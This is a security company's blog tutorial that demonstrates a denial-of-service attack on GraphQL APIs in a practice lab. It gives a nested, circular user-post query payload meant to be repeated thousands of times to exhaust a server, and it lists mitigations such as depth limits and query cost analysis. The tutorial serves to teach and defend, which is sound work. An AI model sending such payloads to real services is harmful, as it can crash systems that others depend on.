In [part 1](https://redfoxsec.com/blog/hacking-graphql-part-1/) of the Hacking GraphQL series, we discussed about the basics of GraphQL. In part 2 of this series, we’re going to try the DoS attack vector and see how adversaries can leverage them. In this post, we are going to use the same setup as part 1 of the series i.e. [GraphQL Security Labs](https://github.com/david3107/graphql-security-labs).

# **Denial of Service (DoS)**

With GraphQL queries we can ask for whatever we want, whenever we want. That’s the amazing part when working with API endpoints, but it also has some serious security implications and pitfalls. Instead of asking for legitimate, useful data, a malicious actor could submit an expensive, nested query to overload the server, database, network, or all of these. Without the right protection applications running GraphQL may open themselves up to a DoS (Denial of Service) attack.

For example, we have the following GraphQL query:

`{`
  `allpost{`
      `edges{`
          `node{`
               `title`
               `body`
               `user{username}`
              `}`
          `}`
     `}`
`}`

We get the following response:

![image](https://github.com/Redfox-Secuirty/Hacking-GraphQL-Pt.-2-/assets/173128884/9e245064-a68a-4f83-ad88-26e43321d1bc)

As can be seen above, a user can have multiple posts and each post is assigned to a single user. In GraphQL language, each post has a user associated with it and each user can have multiple posts ( … and each post has a user … and so on…). The circular relationship could allow adversaries to construct an expensive nested query. Let’s see this in action!

## **Exploitation**

**Step 1:** Create a malicious payload.

`{`
  `allUser{`
       `edges{`
           `node{`
                `username`
                `post{`
                `edges{`
                      `node{`
                           `title`
                           `authorId`
                           `users{`
                                 `username`
                                 `post{`
                                   `# ...repeat times 100000....`
                                `}`
                            `}`
                        `}`
                    `}`
                 `}`
             `}`
         `}`
     `}`
`}`

**Step 2:**  The payload will request nested user-post nodes. It’s worth noting the time taken for the response.

https://redfoxsec1.b-cdn.net/wp-content/uploads/2022/04/2022-04-05-16-18-39.gif

It should be noted that as the number of loops increase, the response time increases as well. Letting this kind of query through is very bad, since it exponentially increases the number of objects loaded and may in some cases crash the entire server. An easy remediation against DoS could be to set a timeout or to set a maximum depth for a given query or to set a query complexity threshold value.

### **Mitigation**

Below are some ways to prevent a DoS from occurring:

> * Limiting the query depth

> * Disabling Introspection

> * Conducting a query cost analysis

> * Auditing the query before sending it to the server

We will be exploring injection attacks in [Part 3](https://redfoxsec.com/hacking-graphql-part-3) of the Hacking GraphQL series.

Stay safe, stay healthy and hack responsibly.

**References:**

> * https://graphql.org/learn

> * https://portswigger.net/burp

> * https://apis.guru/graphql-voyager/

> * https://github.com/portswigger/graphql-raider

By partnering with Redfox Security, you’ll get the best security and technical skills required to execute an effective and thorough penetration test. Our offensive security experts have years of experience assisting organizations in protecting their digital assets through [penetration testing services](https://redfoxsec.com/services/). To schedule a call with one of our technical specialists, call 1-800-917-0850 now.

[Redfox Security](https://redfoxsec.com/) is a diverse network of expert security consultants with a global mindset and a collaborative culture. If you are looking to improve your organization’s security posture, [contact us](https://redfoxsec.com/contact-us/) today to discuss your security testing needs. Our team of security professionals can help you [identify vulnerabilities and weaknesses in your systems and provide recommendations to remediate them](https://redfoxsec.com/services/).

“Join us on our journey of growth and development by signing up for our comprehensive [courses](https://training.redfoxsec.com/).“